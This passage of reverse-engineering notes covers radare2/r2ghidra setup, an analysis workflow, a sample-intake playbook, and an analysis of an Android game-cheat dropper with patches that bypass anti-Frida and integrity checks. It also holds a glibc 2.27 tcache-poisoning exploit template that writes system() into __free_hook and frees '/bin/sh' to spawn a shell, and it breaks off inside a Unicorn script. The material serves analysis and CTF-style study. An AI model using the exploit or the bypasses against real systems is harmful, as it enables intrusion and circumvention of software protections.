| **r2ghidra_sleigh** | 6.1.8 | scoop/apps/radare2/current/lib/radare2/6.1.8/r2ghidra_sleigh/ | sleigh 处理器定义文件 | ✅ 已安装 |

## 推荐但未安装

以下插件通过 `r2pm` 管理，但**大部分不原生支持 Windows**（缺少 `R2PM_INSTALL_WINDOWS` 指令），需要手动从源码编译。

### 反编译类

| 插件 | 用途 | 手动安装难度 | 替代方案 |
|------|------|-------------|---------|
| **r2dec** | 基于 QuickJS 的轻量反编译 | 中 | IDA/Ghidra |
| **r2jadx** | JADX Java 反编译集成 | 高 | jadx CLI |
| **r2apktool** | APK 反编译 | 高 | apktool CLI |
| **r2retdec** | RetDec 反编译 | 高 | IDA/Ghidra |
| **r2snow** | Snowman 反编译 | 中 | IDA/Ghidra |
| **decai** | LLM 驱动反编译（需 API key） | 中 | - |
| **ilspycmd** | .NET 反编译 | 中 | dnSpy |
| **pdq** | 快速 ESIL 反编译 | 低 | - |

### 安全分析类

| 插件 | 用途 | 手动安装难度 | 替代方案 |
|------|------|-------------|---------|
| **r2yara** | YARA 规则扫描 | 高（缺 MSVC .lib） | YARA CLI |
| **r2graph** | 递归函数调用图可视化 | 中 | IDA/Ghidra graph |
| **r2angr** | Angr 符号执行集成 | 高 | angr Python |
| **esilsolve** | Z3 符号执行（ESIL 层） | 中 | angr |
| **r2diaphora** | Diaphora 二进制 diffing | 中 | Diaphora CLI |
| **warrp** | Binary Ninja WARP 签名匹配 | 中 | - |
| **machoke** | CFG 模糊哈希，恶意软件分类 | 中 | - |

### 签名/解析类

| 插件 | 用途 | 手动安装难度 | 替代方案 |
|------|------|-------------|---------|
| **r2kaitai** | Kaitai Struct 签名 | 中 | - |
| **signapk** | APK 签名 | 低 | apksigner |
| **ldid2** | iOS 二进制签名 | 低 | - |
| **r2msdn** | annotate PE/COFF Windows 函数参数 | 中 | - |

### 其他

| 插件 | 用途 | 手动安装难度 | 替代方案 |
|------|------|-------------|---------|
| **r2wakare** | 执行 trace 记录/重放 | 中 | - |
| **gnuboy** | Game Boy 模拟器 | 低 | - |
| **modality** | 集成 angr 与 radare2 | 高 | - |

## 推荐安装顺序

### 1. 必装（立即）

```bash
# r2ghidra 已安装，无需额外操作
```

### 2. 推荐（按需）

```bash
# r2yara（YARA CLI 替代方案）
# 如果不需要在 r2 shell 内直接用 YARA，yara CLI 已足够
yara rules.yar target

# 如果必须在 r2 内用 YARA：
# 需要 Visual Studio Build Tools + r2 源码编译
# 或者使用 PyGhidra 替代
```

### 3. 可选

```bash
# r2dec（QuickJS 反编译）
# 需要从源码编译
cd /tmp && git clone --depth 1 https://github.com/radareorg/r2dec.git
cd r2dec && make && make install

# r2graph（调用图可视化）
# 需要从源码编译
```

## 关键坑

### r2ghidra 使用方式

```bash
# 必须 cd 到 radare2 目录
cd $SCOOP/apps/radare2/current

# 反编译当前函数
./bin/r2.exe -q -c 's main; af; pdg' target.exe

# 反编译指定地址
./bin/r2.exe -q -c 'af; pdg @ 0x401000' target.exe
```

### r2yara 编译受阻

r2 Windows 版只提供 `.lib`（MSVC 格式），MinGW gcc 无法链接。编译 `r2yara.dll` 需要：
- Visual Studio Build Tools + r2 源码
- 或从源码构建完整 r2（耗时）

**替代方案**：YARA CLI + r2 外部命令：
```bash
# 扫描单个文件
yara rules.yar target.bin

# 结合 r2
r2 -q -c '!yara rules.yar target.bin' target.bin
```

### scoop shim 是 PE 复制

scoop 的 `r2` shim 是 `r2.exe` 的 PE 副本，不是 bash 脚本。不要覆盖为 bash 脚本。

```
# 正确
scoop/shims/r2.exe target.exe

# 错误（会导致 "No such file or directory"）
echo '#!/bin/bash ...' > scoop/shims/r2
```

### r2pm 包大多不支持 Windows

```bash
# 典型报错
r2pm -i r2yara
# ERROR: This package does not have R2PM_INSTALL_WINDOWS instructions
```

遇到此类报错，放弃 r2pm，改用手动编译或替代工具。

## 替代工具矩阵

| 需求 | radare2 插件 | 替代方案 |
|------|-------------|---------|
| 伪代码反编译 | r2ghidra/r2dec | IDA Pro / Ghidra |
| YARA 扫描 | r2yara | YARA CLI |
| Java 反编译 | r2jadx | jadx CLI |
| APK 反编译 | r2apktool | apktool CLI |
| 符号执行 | r2angr/esilsolve | angr Python |
| 二进制 diffing | r2diaphora | Diaphora CLI |
| 调用图可视化 | r2graph | IDA/Ghidra graph |
| APK 签名 | signapk | apksigner |

> **建议**：安全分析以 IDA Pro + Ghidra 为主力，radare2 仅作为快速字符串搜索和粗略反汇编的补充。

<!-- from radare2-windows-setup.md -->
# radare2 + r2ghidra 安装与配置

> Windows 10 + Git Bash | 更新时间: 2026-07-17

## 安装 radare2

```bash
scoop install radare2
```

scoop 安装后只有 DLL，缺少 `radare2.exe` / `r2.exe` 可执行文件。需要从官方 release 补充：

```bash
# 下载官方 Windows release
curl -L -o $TMP/r2.zip "https://github.com/radareorg/radare2/releases/download/6.1.8/radare2-6.1.8-w64.zip"
cd /h/tmp && unzip -q r2.zip

# 复制可执行文件到 scoop apps 目录
R2_OFFICIAL="/h/tmp/radare2-6.1.8-w64/bin"
R2_SCOOP="$SCOOP/apps/radare2/current/bin"
cp "$R2_OFFICIAL/radare2.exe" "$R2_SCOOP/"
cp "$R2_OFFICIAL/r2.exe" "$R2_SCOOP/"
# 复制其他工具
for tool in r2pm rabin2 radiff2 rafind2 ragg2 rahash2 rarun2 rasign2 rasm2 ravc2 rax2 r2agent r2r; do
  cp "$R2_OFFICIAL/$tool.exe" "$R2_SCOOP/" 2>/dev/null
done
```

## 安装 r2ghidra

r2ghidra 是 radare2 的 Ghidra 反编译插件（`pdg` 命令）。

### 安装步骤

```bash
# 1. 下载预编译 Windows 插件
curl -L -o $TMP/r2ghidra-w64.zip "https://github.com/radareorg/r2ghidra/releases/download/6.1.8/r2ghidra-6.1.8-w64.zip"
cd /h/tmp && unzip -q r2ghidra-w64.zip -d r2ghidra_ex

# 2. 复制到 radare2 plugins 目录
cp r2ghidra_ex/*.dll $SCOOP/apps/radare2/current/lib/plugins/

# 3. 下载 sleigh 文件
curl -L -o $TMP/r2ghidra_sleigh.zip "https://github.com/radareorg/r2ghidra/releases/download/6.1.8/r2ghidra_sleigh-6.1.8.zip"
cd /h/tmp && unzip -q r2ghidra_sleigh.zip -d r2ghidra_sleigh_ex

# 4. 复制 sleigh 文件
mkdir -p $SCOOP/apps/radare2/current/lib/radare2/6.1.8/r2ghidra_sleigh
cp -r r2ghidra_sleigh_ex/r2ghidra_sleigh-6.1.8/* $SCOOP/apps/radare2/current/lib/radare2/6.1.8/r2ghidra_sleigh/
```

### 使用方式

```bash
# 必须 cd 到 radare2 目录（r2 查找 sleigh home 用相对路径 ./lib/radare2/...）
cd $SCOOP/apps/radare2/current

# 反编译当前函数
./bin/r2.exe -q -c 's main; af; pdg' target.exe

# 反编译指定地址
./bin/r2.exe -q -c 'af; pdg @ 0x401000' target.exe
```

### 关键坑

1. **必须 cd 到 radare2 目录**：r2 查找 sleigh home 用相对路径 `./lib/radare2/6.1.8/r2ghidra_sleigh`，不在当前目录会报 `Cannot find the sleigh home`
2. **scoop shim 是 PE 复制**：scoop 的 `r2` shim 是 `r2.exe` 的 PE 副本，不是 bash 脚本。不要覆盖为 bash 脚本。
3. **r2pm 很多包不支持 Windows**：报 `This package does not have R2PM_INSTALL_WINDOWS instructions`。r2ghidra 需要手动安装。

## 推荐插件

| 插件 | 用途 | 安装方式 |
|------|------|---------|
| **r2ghidra** | Ghidra 反编译 | 手动（见上方） |
| **r2yara** | YARA 规则扫描 | 手动编译（需 yara.h） |
| **r2graph** | 调用图可视化 | 手动编译 |
| **r2dec** | QuickJS 反编译 | 手动编译 |
| **r2jadx** | JADX Java 反编译 | 手动编译 |

> 大多数 r2pm 包没有 Windows 安装指令。安全分析建议用 IDA/Ghidra 替代。

## YARA CLI 安装

```bash
scoop install main/yara
# 提供 yara.exe + yarac.exe，但无 dev 头文件（yara.h）
```

需要 `yara.h` 编译 r2yara 时，从 VirusTotal/yara 源码获取：

```bash
git clone --depth 1 https://github.com/VirusTotal/yara.git
# yara.h 在 include/ 目录
# 编译 libyara.a 需要 VS 或 MinGW + libyara 源码
```

## 验证

```bash
cd $SCOOP/apps/radare2/current
./bin/r2.exe -v                    # 版本
./bin/r2.exe -q -c 'pdg' target    # r2ghidra 反编译
yara --version                     # YARA CLI
```

<!-- from radare2-workflow.md -->
# radare2 工作流 — IDA 不可用时的二进制分析替代方案

## 安装

```bash
scoop install radare2   # Windows (已验证可用)
# 或 apt install radare2 / brew install radare2
```

## 核心工具链

| 工具 | 用途 | 速度 |
|------|------|------|
| `rafind2 -s "pattern" file` | 字符串搜索（返回偏移地址） | ⚡ 秒级 |
| `rabin2 -i file` | 导入符号列表 | ⚡ 秒级 |
| `rabin2 -s file` | 导出符号列表 | ⚡ 秒级 |
| `rabin2 -I file` | 文件信息（架构、类型、入口点） | ⚡ 秒级 |
| `r2 -q -c 'aaa; ...' file` | 完整分析（慢，>10MB 文件可能超时） | 🐌 分钟级 |

## 分析流程（推荐顺序）

### 第一步：快速信息收集（不用 r2）

```bash
# 文件类型
file target

# 架构信息
rabin2 -I target

# 导入（找 http/ssl/json/crypto 相关）
rabin2 -i target | grep -iE 'http|ssl|json|rsa|sign|curl|verify'

# 关键字符串搜索
rafind2 -s "token" target
rafind2 -s "auth" target
rafind2 -s "key" target
rafind2 -s "http" target
rafind2 -s "license" target
rafind2 -s "verify" target
```

### 第二步：r2 精准分析（不用 aaa）

```bash
# 直接跳转到字符串地址看上下文
r2 -q -c 's 0x37da51; pd 20' target

# 找 xref（需要先 aaa，但可以只做局部）
r2 -q -c 'aaa 2>/dev/null; axt @ 0x37da51' target

# 已知函数地址直接反汇编
r2 -q -c 'pd 100 @ 0xeb0254' target
```

### 第三步：批量字符串 + xref

```bash
# 用 Python + radare2 的 JSON 输出做批量分析
r2 -q -c 'aaa; izj' target 2>/dev/null | python -c "
import json, sys
data = json.load(sys.stdin)
for s in data:
    if any(k in s.get('string','').lower() for k in ['token','auth','key','verify']):
        print(f\"0x{s['offset']:x}: {s['string']}\")
"
```

## r2 命令速查

| 命令 | 说明 |
|------|------|
| `ie` | 入口点 |
| `ii` | 导入 |
| `is` | 符号 |
| `iz` | 字符串 |
| `/s pattern` | 搜索字符串 |
| `/x DEADBEEF` | 搜索十六进制 |
| `axt @ addr` | 交叉引用（谁引用了这个地址） |
| `axf @ addr` | 函数调用了谁 |
| `pdf @ addr` | 反汇编函数 |
| `pd N @ addr` | 反汇编 N 条指令 |
| `s addr` | 跳转到地址 |
| `wao nop` | 将当前指令 NOP |
| `ww 0x90 @ addr` | 写入字节 |

## 已知陷阱

1. **r2 对大文件（>10MB）的 `aaa` 很慢**：先用 `rafind2`/`rabin2` 做快速搜索，只在必要时用 `aaa`
2. **r2 的 `iz` 不如 `rafind2 -s` 快**：字符串搜索优先用 `rafind2`
3. **r2 的 xref 需要先 `aaa`**：如果 `aaa` 超时，可以手动 `s addr; /x` 搜索 ADRL/ADD 指令模式
4. **Windows 上 r2 通过 scoop 安装**：shim 自动处理 PATH
5. **IDA 和 r2 可以互补**：IDA 做深度分析，r2 做快速验证和字符串搜索
6. **⚠️ `execute_code` vs `terminal` 路径差异**：`execute_code` 用 Windows Python（`C:/` 路径），`terminal` 用 git-bash（`/tmp/`、MSYS 路径）。在 `execute_code` 中用 `r2` 或读取二进制文件时，必须用 Windows 绝对路径（如 `C:/Users/Administrator/Downloads/target.exe`），不要用 `/tmp/`。在 `terminal` 中两种路径都可以。

<!-- from sample-intake-playbook.md -->
# 样本接管流程（Intake Playbook）

> 拿到样本后「四问 → 启动协议 → 信号路由 → 分轨 → 质量门禁 → 交付」的完整流程。按需读，非硬性规则。

## 1. 四问契约（先对齐再动手）

拿到样本先回答四问；缺材料就出采集计划，不假装分析看不见的目标：

1. **目标是什么**：web / JavaScript / APK / DEX / SO / PE / ELF / Mach-O / PCAP / 固件 / 样本
2. **关键动作**：启动 / 登录 / 搜索 / 上传 / 支付 / 加密 / 校验 / 网络交换
3. **现有材料**：文件 / URL / HAR / PCAP / 日志 / 截图 / dump / 源码 / 只有描述
4. **想要结果**：解释行为 / 定位入口 / 写 hook / 脱壳 / 复现请求 / 出报告

## 2. 启动协议（7 步）

1. 分诊路由：宿主 shell 跑 `file` / 哈希 / 外部保护器识别工具 / `strings` → 按信号路由表定方向
2. 建证据与时间线：`begin_case` + 样本哈希留档（`Get-FileHash` / `sha256sum`，输出 `save_evidence`）
3. 拆 track：static / runtime / loading-unpacking / protocol / data-flow
4. 只加载路由表命中的模块，不整本塞上下文
5. 最小可复现：重建关键请求 / hook / dump，验证假设
6. 每个 mismatch 走系统调试，不猜
7. 报告：新手摘要在前，技术附录在后

## 3. 信号路由表

| 信号 | 先加载 |
|------|--------|
| APK / AAB / DEX / smali / class loader | 外部 APK 静态工具（androguard / apktool）→ android 域 |
| SO / PE / ELF / Mach-O / 汇编 | 外部保护器识别工具 + native 域 references |
| 壳 / packer / loader / OEP | 外部保护器识别工具仅提供候选 → `protection-detection-methodology.md` → 必要时 `packer-handling.md` |
| Frida / Interceptor / spawn / attach | `dynamic-analysis-frida.md` |
| anti-Frida / maps / 端口 / 线程 / Root | `anti-frida-workarounds.md` / `anti-debug-methodology.md` |
| JS hook / fetch / XHR / WebSocket / 签名 | 手工读 Bot 源码 / 外部 JS 分析工具 → web 域 |
| 混淆 / JSFuck / webpack / 控制流平坦化 | `code-obfuscation-deobfuscation.md` |
| sign / token / cookie / 加密请求 | `crypto-analysis-methodology.md` / `custom-xor-cipher-reversal.md` |
| PCAP / TCP / UDP / WebSocket / gRPC | 外部流量分析工具（如 tshark）+ 手工状态推断 → protocol 域 |
| 恶意样本 / C2 / IOC | 外部 IOC 提取工具 / `yara` → malware 域 |
| prompt / model / injection | 对授权端点手工测试 → ai-security 域 |
| 崩溃 / fuzz / minidump / 覆盖率 | `unicorn-templates.md` / 动态分析 |
| CTF / crackme / flag | CTF 流程 + 决策点 |

## 4. 分轨执行

- **static**：strings / imports / xrefs / 符号
- **runtime**：Frida / x64dbg / hook
- **loading-unpacking**：壳 / dump / 重建
- **protocol**：PCAP / HAR / 状态机
- **data-flow**：加密边界 / 关键值追踪

## 5. 质量门禁（负面清单）

- 不因一条字符串推断调用链
- dump 必须校验 headers / mappings / imports / 符号 + 消费工具验证
- 补丁 / 绕过必须 baseline + cold start + warm start + 重复运行对比才算稳定
- 记录工具版本 / 命令 / 路径 / 哈希 / 偏移 / 时间戳 / 首个差异位置
- 证据缺失 → 说明最小下一步该取什么

## 6. 交付物

- 新手摘要（plain summary）
- 证据表 + 置信度
- 技术链：入口 → loader → 校验 / 逻辑 → 输出
- 脚本 / 命令 / fixture / 报告文件
- 局限 / 回滚 / 下一步

## 7. 任务与目标（让用户看得见、能干预）

- 拿到样本即 `todo_write` 建清单：分诊 → 策略 → 逆向 → 报告，每完成一项即时标记
- 多阶段 / 跨轮次目标用 `create_goal` 持久化，用户随时可暂停、改向、停止
- 每个决策点用 `ask_user_question` 给 3-6 个编号选项，由用户选方向
- 用户干预优先于自主推进：被纠正后先对齐方向，不盲目重试

## 8. 边界

- 单一样本低风险：一路干完，每阶段报证据
- 多文件 / 多阶段 / 高风险：先给简短计划 + 完成标准
- 破坏性操作前确认目标与影响范围；原始样本只读

<!-- from self-extracting-shellscript-analysis.md -->
# Self-Extracting Shell Script Dropper Analysis

## Pattern Recognition

Self-extracting shell scripts use `sed` + `gzip` to embed binary payloads:

```bash
# Typical structure
sed -n "$((LINENO+1)),$ p" < "$0" | gzip -c -d > "${target}"
chmod +x "${target}"; "${target}"; rm -f "${target}"
```

**Indicators**: `sed -n`, `LINENO+1`, `gzip -c -d`, immediate self-delete after execution.

## Extraction Workflow

### 1. Find gzip magic bytes (`1f 8b`)
```python
data = open('sample.sh', 'rb').read()
pos = data.find(b'\x1f\x8b')
```

### 2. Decompress and check for nested layers
```python
import gzip
decompressed = gzip.decompress(data[pos:])
# Check if decompressed starts with shell code + another gzip stream
# If yes: find 'exit 127;' marker, split, decompress again
marker = b'exit 127;'
marker_pos = decompressed.find(marker)
if marker_pos >= 0:
    binary_start = marker_pos + len(marker) + 1  # skip newline
    second_gzip = decompressed[binary_start:]
    payload = gzip.decompress(second_gzip)
```

### 3. Handle N layers (recursive decompression)
```python
current = data[pos:]
depth = 0
while current[:2] == b'\x1f\x8b':
    depth += 1
    decompressed = gzip.decompress(current)
    marker = decompressed.find(b'exit 127;')
    if marker >= 0:
        current = decompressed[marker + len(b'exit 127;\n'):]
    else:
        break  # final payload
print(f"Layers: {depth}, Final payload: {len(decompressed)} bytes")
```

## Anti-Analysis Detection (Android ARM64 Shellcode)

### Common /proc scanning pattern
Shellcode reads `/proc/self/maps`, `/proc/self/smaps`, `/proc/self/status`, `/proc/self/fd/` and scans for:
- `frida`, `gum`, `gadget` (Frida detection)
- `TracerPid` non-zero (ptrace detection)
- Character-by-character comparison with hardcoded ASCII values

### Detection bypass: Corrupt XOR-encrypted path strings
If paths are XOR-encrypted (common key: 0xd5), corrupt the first byte:
```python
key = 0xd5
# '/proc/self/maps' XOR 0xd5 = encrypted bytes
# Change first encrypted byte so decrypted path becomes invalid → openat fails
encrypted_paths = [0x327514, 0x327532, 0x327543, ...]  # known offsets
for addr in encrypted_paths:
    data[file_offset + (addr - rwx_va)] = 0xaf  # 'z' XOR 0xd5
```

### Detection bypass: NOP character comparisons
```python
NOP = 0xD503201F  # ARM64 nop
# Find cmp w5, #0x66 ('f'), cmp w5, #0x54 ('T'), cmp w5, #0x67 ('g')
# NOP them to prevent string matching
```

### Integrity hash bypass
Many shellcodes compute a hash of their own code and exit if tampered.
**Critical**: The integrity check exit function uses `b` (unconditional branch), not `bl`.
This means the exit function has no return address — you cannot simply replace it with `ret`.

**Solution**: Bypass the check at the comparison point:
```python
# At the cmp + b.eq that gates the integrity check:
# Change b.eq to b (always succeed)
struct.pack_into('<I', data, check_offset, 0x14000006)  # b #+6
```

## Runtime Dumping (Android)

### Challenge: Process exits before dump
If the binary exits immediately after verification:
1. **Block license server** with iptables to force timeout
2. **Provide required inputs** (card-key, target process) to keep binary alive
3. **Race condition**: Poll /proc/PID/maps and dump /proc/PID/mem via `dd iflag=skip_bytes`
4. **ptrace tool**: Compile static ARM64 binary to intercept exit syscalls (needs NDK)

### dd for /proc/PID/mem (Android toybox)
```bash
# toybox dd supports iflag=skip_bytes (faster than bs=1)
dd if=/proc/$PID/mem of=dump.bin iflag=skip_bytes skip=$START count=$SIZE bs=65536
# bs=1 works but is very slow for large dumps (>1MB)
# bs=4096 with skip=$((START/4096)) is a compromise but loses byte-level precision
```

### I/O error on /proc/PID/mem
If dd/cat returns "read error: I/O error" even when the process appears alive in maps:
- Process may be in `ptrace_stop` state (traced by another debugger) → kill the tracer first
- Process may be exiting during the read → need to prevent exit (hook or ptrace)
- Memory region may have been unmapped by the kernel → check maps again

## Key Tool Gaps on Android Cloud Phones

| Need | Typical State | Workaround |
|------|--------------|------------|
| Python | Not installed | Use shell scripts |
| C compiler | Not installed | Cross-compile from host, push static binary |
| strace | Not available | Download static ARM64 build |
| Frida | May be detected | Rename agent or recompile gadget |

## Case Study: NBG.sh (Tencent Game Cheat RFTools)

- 3-layer gzip nesting → ARM64 Android ELF (4.23 MB)
- XOR 0xd5 encrypted strings (273 found)
- Direct syscalls (svc #0) for ALL file/network operations
- Anti-Frida: scans 9 /proc paths for frida/gum/gadget/TracerPid
- Integrity hash: custom mul+eor+ror+madd chain at 0x3268cc
- Encrypted payload: 1.17MB at RWX+0x10000, entropy 8.0
- Decryption: custom stream cipher, 24-byte blocks, runtime state variables
- License: T3 platform (w.t3yanzheng.com), any card-key accepted
- Driver: /dev/virtpipe-* IPC to running Tencent game process
- Exit trigger: driver connection failure → immediate exit
- Card-key cache: `/data/adb/modules/<module_name>/.t3card` (delete to force slow network verification)
- Virtual pipes: `/dev/virtpipe-common`, `/dev/virtpipe-render`, `/dev/virtpipe-sec` (IPC with game)
- Helper script: `.android_ios.sh` (IMEI spoofing, game prefs modification, property spoofing)

<!-- from uaf-tcache-count-corruption.md -->
# UAF + Tcache Count Corruption (glibc 2.27)

## Technique Overview

When you have a UAF where content is freed but the node/pointer stays, and you can write to the freed chunk, you can corrupt the tcache fd pointer to create a **count/fd mismatch** — the tcache count stays high but the chain is shortened, allowing allocation at arbitrary addresses.

## Standard Tcache Poisoning Problem

Normal tcache poisoning:
1. Free chunk A → tcache count=1, head=A, A->fd=0
2. UAF write to A: A->fd = target
3. Allocate → returns A, head=target, count=0
4. **Can't allocate target because count=0!**

## Solution: Tcache Count Corruption

Free MULTIPLE chunks, then UAF write to the one at the HEAD:

```
1. Free chunks f0, f1, f2, f3, f4 (filler) → tcache count=5
   Chain: f4 → f3 → f2 → f1 → f0
2. Free UAF target f5 → tcache count=6
   Chain: f5 → f4 → f3 → f2 → f1 → f0
3. UAF write to f5: f5->fd = __free_hook
   Chain: f5 → __free_hook (f4,f3,f2,f1,f0 DISCONNECTED!)
   Count still = 6 (but chain only has 2 entries!)
4. Allocate drain0 → returns f5, head=__free_hook, count=5
5. Allocate pwn → returns __free_hook, count=4
6. Write system() to __free_hook!
```

**Key insight**: The tcache count is maintained separately in `tcache_perthread_struct`. When UAF overwrites fd, the chain gets shorter but count doesn't decrease. This creates a mismatch where you can reach the target with count > 0.

## Minimal Version (2 chunks)

```
1. Free f0 → count=1
2. Free f1 (UAF target) → count=2, chain: f1→f0
3. UAF write to f1: f1->fd = __free_hook
   Chain: f1→__free_hook, count=2
4. Drain: alloc returns f1, head=__free_hook, count=1
5. Alloc returns __free_hook! Write system()!
```

## Node/Content Overlap for Arbitrary Write

When content chunk size == node chunk size (both 0xb0):

```
1. Create file A, write 0xa8 bytes → content = 0xb0 chunk
2. rm A from outside CWD → content freed to tcache[0xb0], node stays
3. Create file B → B_node = malloc(0xa8) = A's content chunk!
4. A's content and B's node are the SAME memory
5. UAF echo to A: writes to B's node fields
   - Can set B->content to any address (offset 0x98)
   - Can set B->content_size to any value (offset 0xa0)
6. Echo to B: write_to_file(B, data, len) writes to B->content
```

### Field Layout (0xa8 byte node)

| Offset | Size | Field |
|--------|------|-------|
| 0x00 | 4+4 | type + padding |
| 0x08 | 8 | parent pointer |
| 0x10-0x8F | 128 | children[16] |
| 0x90 | 8 | name pointer |
| 0x98 | 8 | content pointer |
| 0xA0 | 4+4 | content_size + padding |

### Critical: UAF Write Size Matters

| Write Size | Overwrites | Name Preserved? |
|-----------|-----------|----------------|
| 0x90 bytes | type, parent, children | YES (name at 0x90 untouched) |
| 0x98 bytes | + name | NO (name overwritten) |
| 0xA0 bytes | + content | NO |
| 0xA8 bytes | + content_size | NO (all fields controlled) |

**When writing 0xa8 bytes**: Must set name to a valid address for get_node to find the file.

### PIE .dynstr "n\0" Trick

When you need to set name to a valid address containing "n\0" but don't know heap addresses:

The PIE `.dynstr` section contains "n\0" at offset **0x0569** (from symbol name terminators like `strlen\0`).

```python
n_str_addr = pie_base + 0x0569  # "n\0" in .dynstr
# Set name = n_str_addr in UAF write payload
# get_node("n") → strcmp(n_str_addr, "n") → match!
```

This works because `.dynstr` is in the R E LOAD segment which is always mapped.

## Exploit Template (glibc 2.27, Full RELRO, PIE)

```python
import struct

SYSTEM_OFF = 0x4f440       # from libc
FREE_HOOK_OFF = 0x3ed8e8   # from libc

def exploit(conn, libc_base):
    fh = libc_base + FREE_HOOK_OFF
    sc = libc_base + SYSTEM_OFF
    
    # 1. Setup: create 2 files with 8-byte content (0x20 chunks)
    mkdir(conn, 'a')
    cd(conn, 'a')
    touch(conn, 'f0'); echo(conn, b'A'*8, 'f0')
    touch(conn, 'f1'); echo(conn, b'B'*8, 'f1')
    cd(conn, '..')
    
    # 2. Free both (UAF on f1)
    rm(conn, 'a/f0')  # tcache count=1
    rm(conn, 'a/f1')  # tcache count=2, UAF!
    
    # 3. Poison tcache fd
    echo(conn, struct.pack('<Q', fh), 'a/f1')  # f1->fd = __free_hook
    
    # 4. Drain first entry
    touch(conn, 'd')
    echo(conn, b'JUNK'*2, 'd')  # alloc f1, head=__free_hook, count=1
    
    # 5. Allocate at __free_hook, write system
    touch(conn, 'p')
    echo(conn, struct.pack('<Q', sc), 'p')  # __free_hook = system
    
    # 6. Trigger shell
    touch(conn, 's')
    echo_raw(conn, b'/bin/sh\x00', 's')
    rm(conn, 's')  # free → system("/bin/sh")
```

## Pitfalls

| Problem | Cause | Fix |
|---------|-------|-----|
| Wrong libc base → SIGSEGV | Writing to unmapped __free_hook | Need libc leak first |
| Brute-force causes server ban | Too many crashes → rate limit | Wait between attempts, or find leak |
| echo 'n' only prints user input | sysbuf always contains what you typed | NOT a read primitive |
| check() rejects non-printable bytes | Heap/libc addresses have 0x00, 0x7f, etc. | Cannot leak through ls names directly |
| Corrupting sysbuf_ptr → crash on next cmd | All commands read into sysbuf | Don't corrupt sysbuf unless no more cmds needed |
| UAF write 0xa8 bytes → name pointer invalid | name overwritten to 0 | Set name = PIE .dynstr "n\0" address |
| content_size = 0 → free(target) on echo | First write triggers free+malloc path | Set content_size in UAF payload first |

## When NOT to Use This

- **glibc >= 2.29**: tcache has `key` field for double-free detection. Need different approach.
- **No UAF on freed chunk**: If you can only free but not write to freed memory, can't poison fd.
- **Chunk size not in tcache range** (> 0x408): Goes to unsorted bin, different exploitation.

<!-- from unicorn-templates.md -->
# Unicorn 模拟执行脚本模板

> AI 编排器在需要模拟执行验证算法时按需加载。

## 触发条件

- 需要验证加密/解密算法是否正确
- 需要在不运行原始二进制的情况下测试函数输入/输出
- 需要对比标准实现与二进制实际行为

---

## 模板 1: IDAPython 脚本（IDA headless 模式）

> 通过 idat headless 运行，直接从 IDA 数据库读取二进制数据。

```python
# -*- coding: utf-8 -*-
"""summary: Unicorn 模拟执行指定函数

description:
  从 IDA 数据库提取函数代码和所需段数据，用 Unicorn 模拟执行。
  通过环境变量 IDA_FUNC_ADDR 指定目标函数地址。

  IDA_FUNC_ADDR=0x401000 IDA_OUTPUT=task-dir/result.json \

level: intermediate
"""

import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _base import env_str, log, run_headless
from _utils import hex_addr, resolve_addr

import ida_bytes
import ida_funcs
import ida_idaapi
import ida_segment

from unicorn import Uc, UC_ARCH_X86, UC_MODE_32, UC_MODE_64
from unicorn.x86_const import (
    UC_X86_REG_EAX, UC_X86_REG_EBX, UC_X86_REG_ECX, UC_X86_REG_EDX,
    UC_X86_REG_ESP, UC_X86_REG_EBP, UC_X86_REG_EIP,
    UC_X86_REG_RAX, UC_X86_REG_RIP, UC_X86_REG_RSP, UC_X86_REG_RBP,
)


BASE_ADDR = 0x10000000
STACK_BASE = 0x7FF00000
STACK_SIZE = 0x100000
DATA_BASE = 0x80000000


def _collect_function_bytes(func):
    chunks = []
    for chunk in ida_funcs.func_tail_iterator_t(func):
        start = chunk.start_ea
        end = chunk.end_ea
        data = ida_bytes.get_bytes(start, end - start)
        if data:
            chunks.append((start, data))
    return chunks


def _collect_segment_bytes():
    segs = []
    seg = ida_segment.get_first_seg()
    while seg and seg.start_ea != ida_idaapi.BADADDR:
        size = seg.end_ea - seg.start_ea
        if size > 0 and size < 10 * 1024 * 1024:
            data = ida_bytes.get_bytes(seg.start_ea, size)
            if data:
                segs.append((seg.start_ea, data))
        seg = ida_segment.get_next_seg(seg.end_ea)
    return segs


def _setup_emulator(is_64, func_addr, func_bytes_list, all_segs):
    mode = UC_MODE_64 if is_64 else UC_MODE_32
    mu = Uc(UC_ARCH_X86, mode)

    mu.mem_map(BASE_ADDR, 0x10000000)

    for seg_addr, seg_data in all_segs:
        offset = seg_addr % 0x10000000
        end = offset + len(seg_data)
        if end > 0x10000000:
            seg_data = seg_data[:0x10000000 - offset]
        mu.mem_write(BASE_ADDR + offset, seg_data)

    for chunk_addr, chunk_data in func_bytes_list:
        offset = chunk_addr % 0x10000000
        mu.mem_write(BASE_ADDR + offset, chunk_data)

    mu.mem_map(STACK_BASE, STACK_SIZE)
    if is_64:
        mu.reg_write(UC_X86_REG_RSP, STACK_BASE + STACK_SIZE - 0x1000)
        mu.reg_write(UC_X86_REG_RBP, STACK_BASE + STACK_SIZE - 0x1000)
    else:
        mu.reg_write(UC_X86_REG_ESP, STACK_BASE + STACK_SIZE - 0x1000)
        mu.reg_write(UC_X86_REG_EBP, STACK_BASE + STACK_SIZE - 0x1000)

    return mu


def _main():
    addr_str = env_str("IDA_FUNC_ADDR", "")
    if not addr_str:
        return {"success": False, "error": "IDA_FUNC_ADDR 未设置", "data": None}

    ea = resolve_addr(addr_str)
    if ea == ida_idaapi.BADADDR:
        return {"success": False, "error": f"无法解析地址: {addr_str}", "data": None}

    func = ida_funcs.get_func(ea)
    if func is None:
        return {"success": False, "error": f"地址 {hex_addr(ea)} 不属于任何函数", "data": None}

    import ida_ida
    is_64 = ida_ida.inf_is_64bit()
    func_addr = func.start_ea
    func_size = func.size()

    log(f"[*] 模拟目标: {hex_addr(func_addr)} ({func_size} 字节, {'64' if is_64 else '32'}-bit)\n")

    func_bytes_list = _collect_function_bytes(func)
    all_segs = _collect_segment_bytes()

    try:
        mu = _setup_emulator(is_64, func_addr, func_bytes_list, all_segs)
    except Exception as e:
        return {"success": False, "error": f"Unicorn 初始化失败: {e}", "data": None}

    emulated_addr = BASE_ADDR + (func_addr % 0x10000000)
    end_addr = emulated_addr + func_size

    try:
        mu.emu_start(emulated_addr, end_addr, timeout=10 * 1000000)
    except Exception as e:
        return {"success": False, "error": f"模拟执行失败: {e}", "data": None}

    if is_64:
        ret_val = mu.reg_read(UC_X86_REG_RAX)
    else:
        ret_val = mu.reg_read(UC_X86_REG_EAX)

